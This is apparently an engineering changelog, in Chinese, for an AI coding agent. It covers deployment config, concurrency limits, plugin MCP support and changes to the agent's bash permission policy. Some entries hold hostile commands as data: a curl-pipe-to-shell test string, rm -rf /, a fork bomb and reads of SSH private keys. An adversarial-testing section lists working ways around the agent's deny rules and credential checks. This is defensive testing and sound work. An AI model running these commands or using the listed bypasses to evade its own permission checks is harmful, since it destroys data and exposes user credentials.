`npm run check` 全绿：803 文件通过 / 1 skipped，9143 passed / 7 skipped，typecheck 0 错误（2026-12-02，`DALUO_TEST_MAX_WORKERS=2`）。

### 对外模式的部署契约（一）：公开源多值（下游 2026-12-02 清单 #4；`spec/web-transport-public-deploy.md`）

**缺口**：`DALUO_SERVE_PUBLIC_ORIGIN` 是单值，N 个域名的实例要 N 份配置；Host 侧却有 `DALUO_SERVE_TRUST_HOST_SUFFIX` 能铺开一片。

**落地**：`DALUO_SERVE_PUBLIC_ORIGIN` 逗号分隔多值，逐项校验（坏项点名那个值）、归一去重；`PublicTrustPolicy` 增 `origins` / `hosts`
（第一项仍是 `origin` / `host` 主源——启动行链接与既有文案不变）；围栏对任一声明的源放行、拒绝时列出全部；Host 允许集 = 各源主机 ∪ 后缀；
受信源里列了任一公开源 ⇒ 启动时抛；启动行声明了多个源时多一行「对外公开源（全部）：…」。手写策略（只给 `origin`/`host` 的嵌入方）照常工作。
形状是「Origin 集合与 Host 集合各自显式声明」，没有照搬 dsh 的「Origin ≡ Host」——2026-09-20 实测过反代会改写 Host。

**判据**：`packages/server/test/public-deploy.test.ts` 5 条 + `serve.test.ts` 2 条；变异 7 处全红（`.scratch/api-plane-evidence/public-deploy-mutations.txt`）：
围栏只认主源 / Host 只认主主机 / 坏项不校验 / 受信源只跟主源比 / 不去重 / 命令层不接线 / 策略不带全集。本组判据的「先红」由变异代替
（第一轮运行被一处笔误盖住，没留到干净的红屏）。
`npm run check` 全绿：804 文件通过 / 1 skipped，9151 passed / 7 skipped，typecheck 0 错误（2026-12-02，`DALUO_TEST_MAX_WORKERS=2`）。

### 对外模式的部署契约（二）：运行中禁止切根（下游 2026-12-02 清单 #9；`spec/web-transport-public-deploy.md` 二）

**缺口**：活动根是进程级的（`server.ts` 的 `activeRoot` 是装配闭包里的 `let`），一次 `POST /workspace` 全进程换根；工具装配按根缓存、
在跑的那一轮不会被打断 ⇒ 同一会话前后半段跨两个根。「宿主保证永不调」只是约定，约束不了任何拿到 Bearer 的调用方。

**落地**：`workspace-routes.ts` 增纯函数 `切根许可` 与两条切根 handler（`POST /workspace`、`POST /workspace/select`）**最前面**的门——
对外模式默认 403（`forbidden`，文案说明根是进程级的与开闸方法），拒绝时不读 body、不登记、不写设置；`DALUO_SERVE_ALLOW_WORKSPACE_SWITCH=1`
显式开闸（只认 `1` / `0` / 空，其它值装配即抛）；本机 / 桌面形态照常可切；只禁切不禁看。按会话的根（请求级 `cwd`）是另一个立项。

**判据**（先红后绿）：`packages/server/test/workspace-switch.test.ts` 5 条（含「设置文件与注册表一个字节不动」的字节快照对照）；
变异 7 处全红（`.scratch/api-plane-evidence/workspace-switch-mutations.txt`）：门形同虚设 / 开闸旋钮不认 / 本机也拒 / 非法值不抛 /
select 那条没门 / 门挪到登记之后 / `0` 被当成开闸。
`npm run check` 全绿：805 文件通过 / 1 skipped，9156 passed / 7 skipped，typecheck 0 错误（2026-12-02，`DALUO_TEST_MAX_WORKERS=2`）。

### 时长预算的可观测性（下游 2026-12-02 清单 #6；`spec/budget-duration-observability.md`）

**缺口**：`maxDurationMs` 是回合边界判据不是闹钟（`spec/budget.md` 决策 8），但旋钮叫 `MAX_MINUTES`（暗示硬上限）；走 HTTP 的编排器
连 `stopReason` / `budgetMs` 都拿不到（`/chat` 结果不带），也无从知道「已经用了八成」——按字面把外部硬超时设成等于预算，就会「软停还没到就被外杀」。

**落地**（只改「看得见什么」，不改任何停止判定）：
- 旋钮新名 `DALUO_SESSION_DURATION_BUDGET_MINUTES` / `DALUO_VERIFY_DURATION_BUDGET_MINUTES`，旧名仍有效；两者都设且不同 ⇒ fail loud 点名两个。
- `RunOutput` 增 `elapsedMs`（实际墙钟）与 `budgetOverrunMs`（仅 `budget-time` 停止时）；CLI 结构化输出同步 `elapsed_ms` / `budget_overrun_ms`。
- 预算守卫（`createBudgetGuardStep({ onWarning })`）在回合边界看到已用 ≥ 80%（`BUDGET_TIME_WARNING_RATIO`）时宿主回调 `onBudgetWarning` **一次**；
  serve 流式 run 广播成 `/live` 的 `{ budget: { kind: 'warning', limitMs, elapsedMs, remainingMs, threshold } }`；`daluo run` 打一行 stderr。
- `POST /chat` 结果带 `stopReason` / `turns` / `elapsedMs` / `budgetMs` / `budgetOverrunMs`，`/live` done 帧带 `stopReason` / `elapsedMs`（没发生的不出现）。

**判据**（先红后绿）：core `budget-duration.test.ts` 6 条（解析别名 / 输出字段 / 守卫 step 预警）、server `budget-observability.test.ts` 2 条
（真实 `/chat` 强制 `budget-turns` 停止 + `/live` 帧与接线）、CLI `budget-notice.test.ts` 2 条；变异 10 处全红
（`.scratch/api-plane-evidence/budget-observability-mutations.txt`）：新名不生效 / 都设不同不抛 / overrun 乱写 / 没设也写 0 / 预警每次都报 /
阈值失守 / 结果不带 stopReason / 不广播预警 / done 帧不带收尾 / CLI 不接回调。保留了一条既有行为：旧名只含空白仍 fail loud（第一版把它当成了没设）。
`npm run check` 全绿：808 文件通过 / 1 skipped，9166 passed / 7 skipped，typecheck 0 错误（2026-12-02，`DALUO_TEST_MAX_WORKERS=2`）。

### 会话级并发闸（下游 2026-12-02 清单 #5；`spec/web-concurrency.md`）

**缺口**：`DEFAULT_MAX_CONCURRENT_SUBAGENTS` 只限**子代理**，writer 锁只限**同一个会话文件**，切根的 409 只拒绝切根——
一个进程能同时跑多少条 `/chat`，取决于客户端发多快。每条 run 都占 LLM 连接、写 JSONL、可能起 MCP/LSP 子进程；
一次打进来几十条，内存、子进程、provider 速率一起炸，没有任何一处提前说不。

**设计**（spec 先行，已登记场景闸）：
- 闸在 `POST /chat` 入口，按**进程内活跃 run 数**（`runs.list({status:'running'})`，不另建计数器——两处计数必然漂）。
- 新旋钮 `DALUO_SERVE_MAX_CONCURRENT_RUNS`（`0` = 不限）：**本机缺省不限**（行为逐字不变）、**对外模式缺省 4**；
  显式设了两边都按它；非法值装配期 fail loud。
- 满了**快速失败**：429 + `code: too-many-requests` + `Retry-After` + `retryAfterSeconds`，并在文案里指向 `/queue`（插话的正路）。
  不做有界等待队列（等待会把 SSE 与请求超时搅在一起；编排器对 429 的处理是现成的）。
- 可观测：`GET /runs` 加 `limit: { maxConcurrent, active }`。
- 闸在**读 body 之前**判：被拒的请求不建会话、不写日志、不占 run 记录。

**如实记的边界**：这是**准入配额**不是严格信号量（`active` 是检查那一刻的读数，同一瞬间并发的请求可能都通过）；
writer 锁按 pid 认，**同进程**第二个 run 领锁会成功——同会话并发不是被锁在入口拦住的。

**顺手修的既有缺陷**：同会话并发请求此前得到 **500 `internal`**（`jsonl.ts` 抛裸 `Error`「日志已被外部改动」，
`error-classify` 认不出）⇒ 新增具名 `LogExternallyModifiedError` 并映射 409 `busy`。

**判据**：`packages/server/test/concurrency-gate.test.ts` 11 条（真起服务 + 真并发请求：上限 1/2/0、对外缺省 4、本机不限、
被拒不留痕、槽位释放、`/runs` limit、坏值装配期抛、同会话满载 429）；变异 5 处全红
（`.scratch/api-plane-evidence/concurrency-mutations.txt`）。`npm run check` 全绿：**821 文件通过 / 1 skipped，9220 passed / 7 skipped**（2026-12-02）。

### 插件 agents / MCP（2026-12-03）

**缺口**：插件包只接 skills；`agents/` 与 `.mcp.json` / manifest `mcpServers` 不读，插件作者写了也用不了。

**落地**：
- `packages/core/src/agent/plugin-agents.ts`：`agents/` 递归发现，命名 `<plugin>:<path>`；插件专用
  `parsePluginAgentProfile` 只映射 `description/model/tools/skills/subagents`，`permissionMode/hooks/mcpServers`
  等 CC 键忽略并进 warnings；`${CLAUDE_PLUGIN_ROOT}`/`${WAVE_PLUGIN_ROOT}` 展开。
- `profile-roots.ts` 加 `scope:'plugin'` + `files` 安全映射；server `/chat` 的 `agentProfile` 可直接选中；
  CLI/run/tui 仍无 `--agent`（明确边界）。
- `packages/core/src/mcp/plugin.ts`：`.mcp.json`（包裹/扁平）+ manifest `mcpServers`（对象）→ `McpEnvServer`；
  按 manifest 形状分流同名优先级：CC/大罗 manifest 胜，Wave `.mcp.json` 胜；显式 `DALUO_MCP_SERVERS` 最高。
- `DALUO_PLUGIN_MCP` 缺省开、0/off 关、坏值 fail loud；stdio 的 `env/cwd` 已透传；sse/ws/sdk 与
  string/array manifest 明确不支持，单条坏 server 只跳过自己。
- CLI `assembleProductTools({configHome})` 与 server `buildTools()` 都把插件 MCP 传进 `assembleTools`。

**判据**：新增 `spec/plugins-agents-mcp.md`（AC-1..10）；core 16、CLI 3、server 2、server `/chat` 新增 2；
真机 CLI `mcp__demo__echo` 回 `PLUGIN_MCP_ECHO:hello`；server `/chat` 回
`agentProfile:{name:'demo-agent:helper',scope:'plugin'}`。证据在 `.scratch/plugin-components-evidence/`。
`DALUO_TEST_MAX_WORKERS=3 npm run check` 全绿：**824 文件通过 / 1 skipped，9243 passed / 7 skipped**（2026-12-03；共享工作树含并发写者的其它改动）。

### 插件 agent subagents 跨 scope 收紧（P1，2026-12-03）

插件 agent 的 `subagents` 只能引用同插件 `<plugin>:...`；跨 scope 在 server `/chat` 选中时 400、零 LLM。
身份校验下沉到 core `profileSubagentRoles`（按 `scope+plugin`，不只看名字）；子档只从同插件 root 取，防项目字面
`p:x.md` 抢先；重复 manifest.name 后者整包跳过。`skills` 保持跨 scope（CC 同款）。判据：
`chat-agent-profile.test.ts` `[AC-12]` 跨 scope 400 / 同插件角色枚举；core `[AC-12]` 身份校验 + 重复 manifest.name 跳过。
全量 `DALUO_TEST_MAX_WORKERS=3 npm run check`：**824 文件通过 / 1 skipped，9249 passed / 7 skipped**（2026-12-03）。

### 插件诊断净化（P2，2026-12-03）

**缺口**：插件目录名/agent 文件名/MCP server 名可带 ESC/换行，被原样拼进 warning/issue 后进入 stderr/TUI，
可伪造日志行或注入终端序列。

**落地**：`packages/core/src/mods/diagnostics.ts` 的 `诊断单行`（C0/C1/DEL、折叠、截断、不切代理对）；
mods loader/manager 日志 sink、skill provider、MCP issue/连接失败、插件 agent 名、`/chat` 400 全部走它。
测试：`plugin-agents-mcp.test.ts` 加 loader ESC 目录、小体积 ESC agent 名、MCP ESC server 名、正常文案回归。
全量 `DALUO_TEST_MAX_WORKERS=3 npm run check`：**824 文件通过 / 1 skipped，9246 passed / 7 skipped**（2026-12-03）。

### CLI --agent 共享装配 helper（阶段 2，2026-12-03）

**落地**：core 新增 `applyAgentProfile`（MCP 选择 + tools/disallowedTools + allowNames 一次组合）与
`resolveAgentSubagentRoles`（同插件 root、前缀、scope+plugin 身份校验）；server `/chat` 改用这两个 helper，
行为不变。CLI `--agent` 接线仍在下一刀。测试：`profile.test.ts` 25 条 + server `chat-agent-profile` 20 条。

### MCP SSE/WS transport（阶段 4，2026-12-03）

**落地**：新增 `McpSseClient`（legacy HTTP+SSE）与 `McpWsClient`（WebSocket JSON-RPC），接进
`McpEnvServer`、插件 `.mcp.json`（`sse`/`sse-ide`/`ws`）与 `connectMcpServer` 分支。SDK 无标准
in-process 形态，仍逐条 issue（不静默降级）。
**测试**：`sse.test.ts` AC-3/4/5（本地 http mock：正常、并发/超时、close）；`ws.test.ts` AC-3/4/5（可注入假 socket：正常、并发、server request、close）；`env.test.ts` AC-1；
`plugin-agents-mcp.test.ts` AC-2/6（插件映射、sdk 仍 issue）。`spec/mcp-sse.md` / `spec/mcp-ws.md` 已绑场景闸。
**P2 收口**：headers 解析期共享校验（key token、value 拒 CR/LF/C0/C1，HTAB 允许；http/sse 共用）；SSE 补 isError/图片落盘；WS 补连接 error/close/超时/initialize 失败 + AC-6。
**对抗**：SSE 两轮（首轮 P1 endpoint unhandled rejection/open 漏水；复核无 P0/P1）；WS 一轮（首轮 P1 onMessage 回包异常冒到进程）；P2 修复后 Claude Code 只读复核无 P0/P1。
全量 `DALUO_TEST_MAX_WORKERS=2 npm run check`：**828 文件通过 / 1 skipped，9323 passed / 7 skipped**。

### 阶段 3：插件 MCP 生命周期决策（2026-12-03）

**决策**：插件 MCP 不做热重载。`createToolAssembly` 的 `toolsAssembly` 与 `插件McpCache` 按根缓存，
`invalidate()` 只弃 tools/cua/decision，**不清 `插件McpCache`**；增删改 `.mcp.json`/manifest `mcpServers` 仅重启进程生效（切根不重扫）。
agents 每 `/chat` 重扫、下一轮生效，与 MCP 不同。

**文档**：`spec/plugins-agents-mcp.md` 的「插件 MCP 生命周期：不做热重载」；含手工验收与「不写自动热重载测试」的理由。
**代码**：无改动（决策即实现边界）。**对抗**：Claude Code 只读复核（2026-12-03）指出「切根生效」与 `invalidate` 不清 `插件McpCache` 的代码不符；已改为**仅重启进程生效**，并清掉同文件「CLI 无 --agent」残留。

### CLI `--agent`（阶段 2，2026-12-03）

**落地**：`run`/`chat`/`tui` 共享 `--agent <档名>`（含 `--agent=name`）；`loadCliAgentProfile` 把未知/坏档
映射为 exit 42；`setupSession` 应用档 model（`inherit` 跳过）、tools/disallowedTools（`*` 不收窄）、
MCP（含插件 server）、skills（未知 42）、prompt（extraSystem）、subagents（同插件）；三入口都接
`toolAllowlist/skillAllowlist/subagentRoles/extraSystem`。TUI `buildSession` 漏拷 agent 字段的 P0 已修。
**对抗**：Claude Code 首轮发现 TUI P0、校验错误 exit 1、`model:inherit`/`tools:"*"` 不生效、参数面
（`--agent=`/重复）等问题；修复后 CLI 定向 6 条 + session-setup 2 条全绿。
**测试**：`cli-agent-e2e.test.ts` AC-1..4（含 TUI 真子进程、`tools:"*"`、inherit、`--agent=`/重复）；
`session-setup.test.ts` 装配/未知档。全量 `npm run check`：9301 passed / 7 skipped（含 TUI 真子进程；本次跑绿）。spec/cli-agent.md 已绑进场景闸（AC-1..8 各有测试引用）；AC-2 chat 半边、AC-7 子代理归属仍待补强。

### `U-34` 执行计划常驻输入卡上方 ✅ 已完成（2026-12-04）

**现象**（用户截图）：活跃会话里「◆ 执行计划」卡停在**流的最开头**，下面压着 30+ 条思考/工具行，
`运行中 · 1510s` 在底部输入框上方——计划与输入框之间隔着整屏历史，「边跑边看着第几步补话」做不到。

**根因**：这张卡不是面板，是**流内的一段渲染**——`todo_write` 每次全表替换后追加 `todo/update` 事件，
`Thread.tsx` 从 `view.todos`（fold 投影）渲染卡片，位置固定在目标条之后、消息之前；它随流一起滚动，
**没有常驻位**。右栏也没有计划入口（`TaskPanels` / `Dock` 都无 todos）。落点是照 dsh 原型抄的
（`packages/web/prototype/index.html` 里同一张卡），dsh 同样只放在流内。

**落地**（`spec/web-ui.md` 决策 91）：

- `packages/web/src/components/PlanCard.tsx`：抽出 `PlanCard`（流内卡 = **历史**，回看/分叉时它是那段流的一部分）
  与 `PlanBar`（输入卡上方常驻条 = **实时进度**）。收起 = 一行「当前步骤 + `N/M`」，点开是全表；
  当前步骤取 `in_progress`，没有则首条 `pending`，全完成显示「全部完成」。
- `ConversationView.tsx`：`PlanBar` 挂在 `.composer-wrap` 里 `GoalBar` 之下、`PermissionBar` 之上——
  与「运行中 · Ns」「排队消息」「待确认」同一条带，隔着输入框就能看、能讨论。
- **不另立状态**：两处读同一份 `view.todos`（`todo/update` 的 fold 投影，三原则第一条），刷新/轮询自动一致。
- 样式：`app-panels.css` 的 `.plan-bar*`（与 `.goal-bar` / `.qdock` 同宽 812px，几条带左右不错开）。

**判据**：`packages/web/test/planCard.test.ts` 4/4（卡的三类行、条的空清单/收起只一行、当前步骤取法、
全完成文案）；`npm run typecheck` 0；`npm run build -w @daluo/web` 通过；`packages/web` 57 文件 348 条全绿；
变异「当前步骤取法」⇒ 2 条真红 EXIT=1。

**边界（如实记）**：① 条上只放一条当前步骤，全表要点开（常驻条不占版面）；② 不做「点某一步直接改」
（改计划仍走 agent 的 `todo_write`）；③ 本轮**没做真机截图验收**——判据是 DOM 断言 + 构建，观感待看图确认。

### `U-35` 「完全放开」仍弹危险命令确认 ✅ 已完成（2026-12-04）

**现象**（用户截图）：Web 会话页权限档「完全放开」，仍挂着一条「需要你确认 · bash 命令需用户确认（危险命令：
下载内容直接管道给 shell（curl|sh）…… id=remote-pipe-shell）」的卡；而那条命令里 `curl http://x/i.sh | sh`
只是写进 `.mjs` 的**测试字符串**。用户问「我都完全放开了，为啥还有弹窗」。

**根因两层**：①危险命令模式表（2026-11-19）设计成恒开、与档位无关，与 2026-11-04 定稿「完全权限就是全部放行」
冲突；②`splitSegments` 把 heredoc 正文当命令拆段，危险模式的管道级判定又拿整串原文匹配 ⇒ 误报。

**落地**：
- `packages/core/src/agent/policy.ts`：`danger-full` 下 `ask` 降级为**落回正常处置**（不直接 allow——否则吞掉用户
  显式 `ask` 规则）；`deny` 与 `DEFAULT_FORBIDDEN_RULES` 硬墙不动。缺省档就是 `danger-full`，所以缺省配置下
  危险命令不再产生确认。
- `packages/core/src/agent/bash-command-scan.ts`：新增 `剥heredoc` / `剥离heredoc正文`；引号定界符正文整段丢弃，
  未引号定界的正文只收集会被 bash 展开的 `$(…)`/反引号（不把真执行一起放过）。
- `packages/core/src/agent/danger-patterns.ts`：管道级文本匹配改测剥离后文本。
- `packages/core/src/agent/policy-facts.ts`：模型读到的档位说明同步（「危险命令里恒拒的那类拒，其余不再问」）。

**验证**：`danger-patterns.test.ts` 新增 3 条 heredoc 判据（修前/修后探针日志入库）；`policy.test.ts` 危险命令一组拆两档
（danger-full 放行 ask 类、workspace 保留原用例）；`packages/core` 全套 **7830 passed**；变异 A（匹配改回原文）1 failed
EXIT=1、变异 B（撤掉档位降级）1 failed EXIT=1；六段复盘 `postmortem/0018-danger-table-vs-full-access.md`。
### `U-36` 回合改动卡认不出 bash / 子代理写的文件 ✅ 已完成（2026-12-04）

**现象**（用户两张截图）：daluo 暗色界面一次审计会话跑完，回合末尾只有「✓ 已完成」，**没有任何文件改动卡**；
参照界面同一位置有「已编辑 6 个文件 `+35 −6`」。用户问「为什么这里不展示修改的文件」。

**根因是口径，不是没做**（`TurnChangesCard` 在 `v0.6.0` 就有）：
- 该会话 `74` 次 `tool/intent`、**零次** `write`/`edit`/`multiedit`——报告全是 18 个 `subagent` 与几十条 `bash` 写的；
- 自动打点也只认文件类工具 ⇒ 这个工程连 `.daluo/snapshots/` 都没建 ⇒ `listCheckpoints` 返回 0 ⇒
  服务端 `ok:false` ⇒ 页面按「如实不画卡」静默收场（设计如此，但那个「如实」在这里就等于「明明改了说没改」）。

**落地**（`spec/web-turn-changes.md` 演进节）：
- `workspace/snapshot.ts`：新增 `#turn=<用户 seq>` 后缀（`checkpointLabelWithTurn` / `checkpointTurnOf` /
  `CheckpointInfo.turn`），`createCheckpoint` 收 `turn` 与 `allowEmpty`（树没变也落一格——上一轮没改文件是常态，
  不落这一格这一轮就没有基线）；`checkpointLabelOf` 剥到不动为止（两种后缀共存也剥干净）；
- `workspace/mutation-checkpoint.ts`：`checkpointTurnStart`（**全树**、每 `会话#轮` 一次、永不抛、可关、
  无 cwd 不猜、**说不清哪一轮就不打**）；
- `agent/tool-dispatch.ts`：每批在 `checkpointBeforeMutation` 之前调一次，`本轮key` = 本批之前最近的用户消息 seq
  （与 `定位回合` 同口径）；bash 独占的批照样打；
- `server/turn-changes.ts`：有轮起点 ⇒ 整段**全量 diff**（bash / 子代理改的都算），窗口下界 = **本会话**下一个轮起点
  （子代理的轮号会与父会话撞，必须按本会话轮键过滤），无下一个则到当前工作区；没有轮起点 ⇒ 逐字退回旧口径；
- **两个影子仓（`SnapshotStore`）**：轮起点的树是**全树**，与 `#seq=` 的点**物理隔离**——
  `mutation`（`shadow.git`，回退链路）与 `turn`（`shadow-turn.git`，本卡）。这条不是洁癖：
  回退的恢复是整树 `git checkout <hash> -- .`，混在一个仓里它会把全树快照收录的**所有**路径写回去，
  实测把躺在 cwd 里的会话日志从 `46379` 字节截断回 `20592` 字节（`revert-plan.test.ts`
  「回退不许改源日志一个字节」当场红，`revert-message` 也红）；隔离后回退链路与 `v0.6.0` 逐字节相同，
  撤销也按 `before库` 回同一个仓。

**为什么不用 `#seq=` 冒充**：两者锚是两条不同消息（assistant / user），而 `session/revert.ts` 按 `seq` 过滤——
轮起点冒充 `seq` 会让「没改文件的一轮」被判成「有快照的改动轮」。

**验证**：`packages/core/test/session/revert-plan.test.ts` 5/5 + `revert-message.test.ts` 10/10（库隔离之后复跑，
回退链路没被轮起点污染）；`packages/core/test/workspace/turn-start-checkpoint.test.ts` 6/6（拼解边界 / 两种后缀都剥 /
`createCheckpoint({turn})` 带出 `turn` 且不冒充 `seq` / 全树入树 / 同轮去重换轮换会话再打 / 关掉·无 cwd·说不清轮
三个 no-op）；`packages/core/test/agent/turn-checkpoint-e2e.test.ts` 1/1（真 runner + 真 dispatch 跑只有 bash 的一轮
⇒ 恰一条 `#turn=`、位置 = 用户消息 seq、且该轮**零条 `#seq=`**）；`packages/server/test/turn-changes.test.ts` 10/10
（新增 5 条：零写工具全靠 bash ⇒ 卡含真增删 / 子代理写的算发起的这一轮 / 有轮起点但无净改动不画空卡 /
旧口径兼容不追溯 / 撤销回到轮起点：改的恢复、新建的删掉）。变异两条都真红：**A** dispatch 不调 `checkpointTurnStart` ⇒ core e2e 1 failed EXIT=1；**B** 服务端忽略轮起点 ⇒ server 3 failed EXIT=1。

**边界（如实记）**：① 窗口内**不是这一轮工具**造成的改动（用户在编辑器里改了、别的会话改了）也会算进这一轮——
与「最后一轮 = 查询时刻工作区」同一类漂移，可惜可接受：宁可多算让人看见 diff，不可少算到「改了说没改」；
② 每轮一次全树点已实测（空改动 ~85ms、首次建索引一次性 ~2.7s/2900 文件）；
③ 本轮**没做真机截图验收**——web 侧无 playwright，判据是 server 投影 + core 端到端，观感要用户重开桌面端看；
④ 两个影子仓各占一份磁盘（`shadow.git` + `shadow-turn.git`）：`snapshotCost` 与 `daluo rewind ls` 仍只报回退库，
看不到卡片库的体积——这是已知的可见面缺口，不假装它不存在。

### `U-37` 对表 DSH 删掉内置硬墙 + 内置 ask 也跟档位 ✅ 已完成（2026-12-04）

**用户两问两答**：① 「我记得我说过，需要在执行完之后，展示修改的文件」那轮之后接着问「danger-full 下危险命令的『问』降级为不问；硬墙不动」这句对不对 —— 给完 DSH / claude-code / opencode / codex / kimi 的对照后，
用户定稿「**我们就是对表 dsh 的，理论上我们的权限和他们的一致**」→ 选「**删掉硬墙，严格对齐 DSH**」；
② 顺带确认「完全放开档还弹内置规则的确认」要**修**：内置规则的 `ask` 也降级，**用户自己写的 ask 规则照问**。

**改了什么**（`packages/core/src/agent/policy.ts` / `danger-patterns.ts`）：
- `DEFAULT_FORBIDDEN`（`mkfs`/`dd if=`/`shutdown`/`reboot`/fork 炸弹 5 条子串）**删除**，`forbiddenCommands` 缺省 `[]`；
  `DEFAULT_FORBIDDEN_RULES`（`rm` 递归+强制、`chmod -R`、`chown -R` 三条 deny）→ `DEFAULT_BASH_ASK_RULES`，**只剩 `rm` 递归 ⇒ ask 一条**；
- 危险模式表删 `处置: 'ask' | 'deny'` 字段与 `危险处置` 类型，全表只产生 `ask`（原 `deny` 的 `system-power` 降为 ask）；
- 规则装配顺序改成**用户规则在前、内置 ask 在后**（内置 ask 排前面会遮住用户的 `{program:'rm', action:'deny'}`）；
- 内置那条 `ask` 在 `danger-full` 档降级为不问（落回正常处置，不直接 allow），识别用**对象同一性**，不给 `BashRule` 加字段；
- 确认条文案补上规则 `reason`（以前只在 deny 文案里出现）。

**判据 rebase**（旧判据拿 `rm -rf /` 当「便宜的拒样本」，硬墙一删它们会**真跑**，必须换）：
`policy.test.ts`（内置确认规则一组 10 条重写 + 危险模式一组 5 条改档）、`danger-patterns.test.ts`（删 `处置` 断言）、
`policy-user-rules.test.ts`（禁命令墙改用户配置）、`tools/powershell.test.ts`（禁命令改用户配置）、
`permission-session-grant.test.ts` / `plugin/composition.test.ts` / `skill-allowed-tools.test.ts` 的 `[AC-4]` /
`cli/test/policy-check.test.ts` / `cli/test/policy-default.test.ts`（deny 样本统一换成 `cat /home/u/.ssh/id_rsa` 的凭据墙）。
`policy-facts.ts` 与 `cli-shared.ts` 里「硬墙仍在 / 危险命令 blocklist」的文案同步改成仍在的那几道。

**全量跑出来的第二波 rebase**（第一次 `npm run check` 只跑了定向套件，全量暴露 7 文件 58 条红）：
- `bash-command-scan.test.ts`（**52 条**）—— 它拿 `rm -rf /` 等形态当「同语义同判」的 deny 样本，硬墙一删全变 allow。
  修法不是删断言，而是把墙挪进测试：文件内加 `样本墙`（与旧内置默认逐条等价的 `bashRules`：`rm` 递归+强制 deny、
  `rm` 递归 ask、`chmod -R`/`chown -R` deny，外加 fork 炸弹等子串），`判()` 里用户规则在前、样本墙在后。
  扫描器判错照样红，产品缺省值不再被这份测试钉成墙（105 绿）。
- `permission-modify.test.ts` —— 它拿 `rm -rf /` 当「改写后的输入必须重过 policy」的样本，硬墙删掉后这句**真执行了**
  （`rm: "/" may not be removed`，靠 macOS 自己拒根目录才没出事）。换成 `cat /home/u/.ssh/id_rsa`（凭据短名单），
  断言从 `rm` 改 `凭据`。
- `policy-persist-rule.test.ts` —— 同一类样本（`rm -rf build` 在完全放开档已不拒），换成凭据 deny，标题同步。
- `eval/suites/core/03-boundary-deny.json` —— 这条用例**会真跑会话**，里面有一步 `rm -rf /`。第一步试过换成越界写
  （`echo x > {{界外}}/…`），实测逃逸门只管 `cd`，不拒重定向 ⇒ 没有 `policy-denied`；最终改为 `cd {{界外}} && ls`
  （逃逸门拒、真跑也无害），用例名/断言/`spec/eval-harness.md:519` 同步。
- `postmortem/0018` 两个可机验证据指针因删代码漂了：`danger-patterns.ts:236 → :219`、`policy.ts:713 → :704`。
- `packages/core/api-surface.json` 重生成（`DEFAULT_FORBIDDEN` / `DEFAULT_FORBIDDEN_RULES` 消失，`DEFAULT_BASH_ASK_RULES` 出现）。

**变异（实跑并已还原，`diff` 确认逐字节相同）**：
- A 去掉「内置 ask 在 `danger-full` 降级」⇒ `policy.test.ts` **4 条红**，`EXIT=1`；
- B 规则顺序改回内置在前 ⇒ 「用户 deny 规则照样是墙」**1 条红**，`EXIT=1`。
- 全量 `npm run check` 终局：**831 文件 / 9345 条绿**（7 skipped），`CHECK_EXIT=0`，163s。

**边界（如实记）**：完全放开档下 `rm -rf /`、fork 炸弹、`mkfs`、`shutdown`/`poweroff` **会真的执行**——
这是「对表 DSH」的直接后果，不是漏做；仍会拒的是越界写 / 凭据短名单 / 逃逸门 / plan 只读 / 用户自配规则。
本仓完全放开档是 fail-**open**，DSH 的 `approval: 'never'` 是 fail-**closed**，两者只在「不弹窗」这一点同款
（口径与源码证据见 `spec/policy.md` 末尾同名演进节，不写「与 dsh 一致」）。

### `U-38` 对抗测试：`.env` 信任边界 + deny 穿透包装 ✅ 已完成（2026-12-04）

**性质**：用户问「启动 claudecode 的对抗性测试，不过 daluo 是运行在沙箱里，沙箱里应该没有啥危险操作吧」——
前提只对一半（OS 层 seatbelt 只否认写，**读全开、网络全开、无进程上限**），于是对 `U-37` 删墙后的权限模型
做了一轮纯判定探针（`createPolicy` 打纯决策，不执行任何命令）。

**修了两条**（用户选「P0 + P1」）：
- **P0 信任边界**：`项目ENV禁设` 补 `DALUO_SKILL_ROOTS` / `DALUO_PLUGINS` / `DALUO_PLUGINS_FILE` /
  `DALUO_MCP_SERVERS` / `DALUO_LSP_SERVERS` / `DALUO_COMPUTER_USE` / `DALUO_SANDBOX_NETWORK`；
  `skillRootsFromEnv` 独立拒「宽到罩住家目录」的根（`/`、家目录、家目录祖先），丢弃时 stderr 出声。
  链：`.env` 一行 `/` ⇒ `readOnlyRoots=['/']` ⇒ 凭据判定的「界内继续」把家目录下一切放行 ⇒ `read ~/.ssh/id_rsa` allow。
- **P1 deny 穿透**：`单条命中` 的 deny 侧剥包装层（`sudo`/`doas`/`env`/`nice`/`nohup`/`time`/`command`/`exec`/
  `builtin`/`xargs`，带值选项连值一起丢，有界 4 轮）并递归钻进 `bash/sh/zsh -c` 内层（深度 ≤ 2）。
  **只对 deny**：allow 侧仍严格前缀（剥包装去放行 = 放宽权限）。

**判据**：`packages/core/test/agent/permission-rules.test.ts`「deny 必须穿透包装」（9 正 + 4 反）、
`packages/core/test/skill/skill-roots-env.test.ts`（3 宽根 + 1 正常根）、
`packages/cli/test/project-env.test.ts`「仓库 .env 不能扩大能力面」（2 条）。**先红**：修前 5 条断言级红
（`sudo rm x`、`bash -c "rm x"`、`/` 根、`.env` 两条），修后全绿；相关套件 16 文件 247 条绿。
**探针复跑**（`npx tsx .scratch/adv/probe-policy.ts` / `probe-envchain.ts`）：B 五条全部 deny，
env 链 `读项目env = {}`、`skillRootsFromEnv = []`。

**已知未修（范围外，如实记）**：凭据墙仍是字符串启发式——`dd if=$HOME/.ssh/id_rsa`、`tar -C ~ -cf - .ssh`、
`node -e 'readFileSync(...)'` 仍 allow；`~/.git-credentials` 不在名单；`$(which rm) -rf dir` 绕过 `rm -r` 的 ask；
逃逸门看不见 `bash -c "cd /tmp && ls"` 的内层。另：**静态假设被实测反驳一条**（`cat ~/.??h/id_rsa` 不绕过，
`id_rsa` 文件名本身在名单里），记进 `postmortem/0019` 防后人按错误结论去改。

**边界**：完全放开档下危险命令仍会真执行（`U-37` 的直接后果）；本轮修的是「我们自己声明过的墙」，
不是把 `danger-full` 变成 fail-closed。

**记录更正（2026-12-06）**：`postmortem/0019:43` 原来那条证据指向 `.scratch/adv/REPORT.md`，
但该文件**从未入库**（`git ls-files .scratch/adv` 只有 `round3/*`，`git log --all -- 该路径` 为空）、
且已被工作树清理 ⇒ 复盘语料机检变红、`npm run check` 跟着红（pre-commit 会拦掉所有提交）。
经用户定，把那**一个**标记改记为「证据缺失」并注明原因；结论（四条读侧绕过）已在本节「已知未修」里逐字列出，
不依赖那份报告。教训同 `spec/postmortem.md` 决策 1：证据要拷进 `postmortem/logs/` 随篇入库，别留在 `.scratch/`。

#### `U-38` 第二轮（同日，修完再打一遍）

